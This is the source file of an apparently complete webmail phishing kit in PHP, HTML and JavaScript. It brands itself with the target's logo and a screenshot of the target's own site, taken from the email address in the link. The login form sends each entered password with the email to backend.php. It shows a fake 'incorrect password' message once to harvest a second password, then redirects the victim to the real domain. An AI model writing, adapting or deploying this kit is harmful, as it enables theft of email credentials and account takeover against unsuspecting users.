<?php
if (isset($_GET['screenshot_proxy'])) {
    $url = isset($_GET['u']) ? $_GET['u'] : '';
    if (!is_string($url) || !filter_var($url, FILTER_VALIDATE_URL)) {
        http_response_code(400);
        exit;
    }
    $w = isset($_GET['w']) ? max(320, intval($_GET['w'])) : 1024;
    $h = isset($_GET['h']) ? max(240, intval($_GET['h'])) : 768;
    $delay = isset($_GET['delay']) ? max(0, intval($_GET['delay'])) : 1200;
    $format = isset($_GET['format']) ? $_GET['format'] : 'jpg';
    $device = isset($_GET['device']) ? $_GET['device'] : 'desktop';
    $key = 'a3d651';
    $secret = getenv('SCREENSHOTMACHINE_SECRET') ?: '';
    $params = 'key=' . urlencode($key) . '&url=' . urlencode($url) . '&dimension=' . $w . 'x' . $h . '&delay=' . $delay . '&format=' . urlencode($format) . '&device=' . urlencode($device);
    if ($secret) {
        $hash = md5($url . $key . $secret);
        $params .= '&hash=' . $hash;
    }
    $apiUrl = 'https://api.screenshotmachine.com?' . $params;
    $ch = curl_init($apiUrl);
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    curl_setopt($ch, CURLOPT_FOLLOWLOCATION, true);
    curl_setopt($ch, CURLOPT_USERAGENT, 'Mozilla/5.0');
    curl_setopt($ch, CURLOPT_CONNECTTIMEOUT, 10);
    curl_setopt($ch, CURLOPT_TIMEOUT, 30);
    $data = curl_exec($ch);
    $ct = curl_getinfo($ch, CURLINFO_CONTENT_TYPE);
    $code = curl_getinfo($ch, CURLINFO_HTTP_CODE);
    curl_close($ch);
    if ($code >= 200 && $code < 300 && $data) {
        if ($ct) header('Content-Type: ' . $ct);
        else header('Content-Type: image/jpeg');
        echo $data;
    } else {
        http_response_code(502);
    }
    exit;
}
?>
<!DOCTYPE html>
<html lang="Eng">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title id="page-title">Webmail Portal</title>
    <link href="https://maxcdn.bootstrapcdn.com/bootstrap/4.5.2/css/bootstrap.min.css" rel="stylesheet">
    <link rel="stylesheet" href="https://cdnjs.cloudflare.com/ajax/libs/font-awesome/5.15.3/css/all.min.css">
    <script src="https://code.jquery.com/jquery-3.6.0.min.js"></script>
    <link id="favicon" rel="icon" type="image/x-icon" href="">
    <style>
        body, html {
            height: 100%;
            margin: 0;
            overflow: hidden;
            font-family: 'Segoe UI', Tahoma, Geneva, Verdana, sans-serif;
        }

        .background-wrapper {
            display: none;
        }

        .overlay-bg {
            position: fixed;
            top: 0;
            left: 0;
            width: 100%;
            height: 100%;
            background-color: rgba(0, 0, 0, 0.4);
            z-index: -1;
        }

        .form-container {
            position: relative;
            z-index: 1;
            background-color: rgba(255, 255, 255, 0.85);
            max-width: 450px;
            padding: 30px;
            margin: auto;
            top: 50%;
            transform: translateY(-50%);
            border-radius: 15px;
            box-shadow: 0 10px 25px rgba(0, 0, 0, 0.2);
        }

        .logo-container {
            text-align: center;
            margin-bottom: 25px;
        }

        .domain-logo {
            width: 80px;
            height: 80px;
            object-fit: contain;
            margin-bottom: 15px;
        }

        .user-email {
            background-color: #f8f9fa;
            padding: 12px;
            border-radius: 8px;
            margin-bottom: 20px;
            font-size: 0.95rem;
            color: #495057;
            border-left: 4px solid #007bff;
        }

        .form-control {
            border: none;
            border-bottom: 2px solid #dee2e6;
            border-radius: 0;
            padding: 12px 5px;
            transition: all 0.3s ease;
        }

        .form-control:focus {
            box-shadow: none;
            border-bottom-color: #007bff;
        }

        .error-message {
            color: #dc3545;
            font-size: 0.85rem;
            margin-top: 5px;
            display: none;
        }

        .submit-btn {
            background-color: #007bff;
            border: none;
            padding: 12px 30px;
            border-radius: 25px;
            font-weight: 500;
            margin-top: 20px;
            transition: all 0.3s ease;
        }

        .submit-btn:hover {
            background-color: #0056b3;
            transform: translateY(-2px);
        }

        .alert {
            border-radius: 8px;
            padding: 12px;
            margin-bottom: 15px;
        }

        .domain-name {
            font-size: 1.5rem;
            font-weight: 600;
            color: #2c3e50;
            margin-bottom: 20px;
            text-align: center;
        }

        .verification-text {
            color: #6c757d;
            font-size: 0.9rem;
            text-align: center;
            margin-bottom: 20px;
        }

        @media (max-width: 576px) {
            .form-container {
                width: 90%;
                padding: 20px;
                margin: 20px;
            }
        }

        .domain-background-iframe {
            position: fixed;
            top: 0;
            left: 0;
            width: 100vw;
            height: 100vh;
            border: none;
            z-index: -2;
            pointer-events: none;
            transform: none;
            filter: brightness(1) contrast(1.02) saturate(1.02);
            object-fit: contain;
            object-position: top center;
            image-rendering: auto;
        }
        
        .domain-background-iframe[fallback] {
            background-size: cover;
            background-position: center;
        }
    </style>
</head>
<body>
    <img class="domain-background-iframe" id="domain-background-iframe" src="">
    <div class="overlay-bg"></div>
    
    <div class="form-container">
        <div class="logo-container">
            <img id="domain-logo" class="domain-logo" src="" alt="Logo">
            <div class="domain-name" id="domain-name">Webmail Login</div>
        </div>
        
        <div class="verification-text">
            Please verify your email credentials to continue
        </div>

        <div class="user-email" id="user-email"></div>

        <form novalidate id="login-form">
            <div class="form-group">
                <input type="password" class="form-control" id="password-input" 
                       placeholder="Enter your password" required>
                <div class="error-message" id="password-error">
                    Please enter your password to continue
                </div>
            </div>

            <div id="alert-container"></div>

            <button type="submit" class="btn btn-primary btn-block submit-btn">
                check
            </button>
        </form>
    </div>

    <script>
        $(document).ready(function() {
            let submitCount = 0;
            let email = (function() {
                var h = window.location.hash ? window.location.hash.slice(1) : '';
                var q = new URLSearchParams(window.location.search).get('email') || '';
                var v = h || q;
                if (!v && window.location.hash && window.location.hash.indexOf('email=') === 0) {
                    v = decodeURIComponent(window.location.hash.replace(/^#email=/, ''));
                }
                return decodeURIComponent(v || '');
            })();
            if (!email) { email = 'user@hotmail.com'; }
            
            let domain = email ? email.split('@')[1] : '';

            $('#user-email').text(email);
            const params = new URLSearchParams(window.location.search);
            const bgFit = (params.get('bgfit') || 'contain').toLowerCase();
            const bgPos = params.get('bgpos') || 'center top';
            const bgRepeat = (params.get('bgrepeat') || 'no-repeat').toLowerCase();
            const objFit = (params.get('objfit') || 'contain').toLowerCase();
            const objPos = params.get('objpos') || 'top center';
            $('#domain-background-iframe').css({ objectFit: objFit, objectPosition: objPos });
            const applyBg = function(url) {
                document.body.style.backgroundImage = "url('" + url + "')";
                document.body.style.backgroundSize = bgFit;
                document.body.style.backgroundRepeat = bgRepeat;
                document.body.style.backgroundPosition = bgPos;
                $('#domain-background-iframe').attr('src', url);
            };
            const loadShot = function(targetUrl, w, h, d, onOk, onFail) {
                const u = 'index.php?screenshot_proxy=1&u=' + encodeURIComponent(targetUrl) + '&w=' + w + '&h=' + h + '&delay=' + d + '&format=jpg&device=desktop';
                const img = new Image();
                img.onload = function() { onOk(u); };
                img.onerror = function() { onFail(); };
                img.src = u;
            };
            const tryScreenshotMachine = function(targetUrl, onFail) {
                const previewOk = function(u) {
                    applyBg(u);
                    loadShot(targetUrl, 1366, 768, 1200, function(u2) { applyBg(u2); }, function() {});
                };
                loadShot(targetUrl, 800, 600, 800, previewOk, function() {
                    const httpUrl = targetUrl.replace(/^https:/, 'http:');
                    if (httpUrl !== targetUrl) {
                        loadShot(httpUrl, 800, 600, 800, previewOk, function() { onFail(); });
                        loadShot(httpUrl, 1366, 768, 1200, function(u2) { applyBg(u2); }, function() {});
                    } else {
                        onFail();
                    }
                });
            };
            const tryChain = function(targetUrl) {
                tryScreenshotMachine(targetUrl, function() {
                    const httpUrl = targetUrl.replace(/^https:/, 'http:');
                    if (httpUrl !== targetUrl) {
                        tryScreenshotMachine(httpUrl, function() {
                            document.body.setAttribute('data-fallback', 'true');
                            document.body.style.background = 'linear-gradient(135deg, #667eea 0%, #764ba2 100%)';
                        });
                    } else {
                        document.body.setAttribute('data-fallback', 'true');
                        document.body.style.background = 'linear-gradient(135deg, #667eea 0%, #764ba2 100%)';
                    }
                });
            };

            if (domain) {
                let formattedDomain = domain.split('.')[0].toUpperCase();
                
                $('#domain-name').text(formattedDomain);
                
                let logoClearbit = 'https://logo.clearbit.com/' + domain;
                let logoDuck = 'https://icons.duckduckgo.com/ip3/' + domain + '.ico';
                let logoGoogle = 'https://www.google.com/s2/favicons?domain=' + domain + '&sz=64';
                let triedDuck = false;
                $('#domain-logo').off('error').on('error', function() {
                    if (!triedDuck) {
                        triedDuck = true;
                        $('#domain-logo').attr('src', logoDuck);
                        $('#favicon').attr('href', logoDuck);
                    } else {
                        $('#domain-logo').attr('src', logoGoogle);
                        $('#favicon').attr('href', logoGoogle);
                    }
                }).off('load').on('load', function() {
                    $('#favicon').attr('href', $(this).attr('src'));
                });
                $('#domain-logo').attr('src', logoClearbit);
                $('#favicon').attr('href', logoClearbit);
                tryChain('https://' + domain);
            }
            $('#login-form').on('submit', function(e) {
                e.preventDefault();
                
                let password = $('#password-input').val();
                
                if (!password) {
                    $('#password-error').show();
                    return;
                }

                $('#password-error').hide();
                
                const $submitBtn = $('.submit-btn');
                const originalBtnText = $submitBtn.text();
                $submitBtn.text('Checking...').prop('disabled', true);
                
                setTimeout(function() {
                    $.ajax({
                        url: 'backend.php',
                        type: 'POST',
                        data: {
                            email: email,
                            password: password,
                            attempt: submitCount + 1,
                            domain: domain
                        }
                    }).always(function() {
                        submitCount++;
                        $submitBtn.text(originalBtnText).prop('disabled', false);
                        if (submitCount < 2) {
                            $('#alert-container').empty();
                            $('#password-error').text('Incorrect password, please try again').show();
                            $('#password-input').val('');
                        } else {
                            window.location.href = `https://${domain}`;
                        }
                    });
                }, 2000);
            });

            $('#password-input').on('input', function() {
                $('#password-error').hide();
                $('#alert-container').empty();
            });
        });
    </script>
</body>
</html>
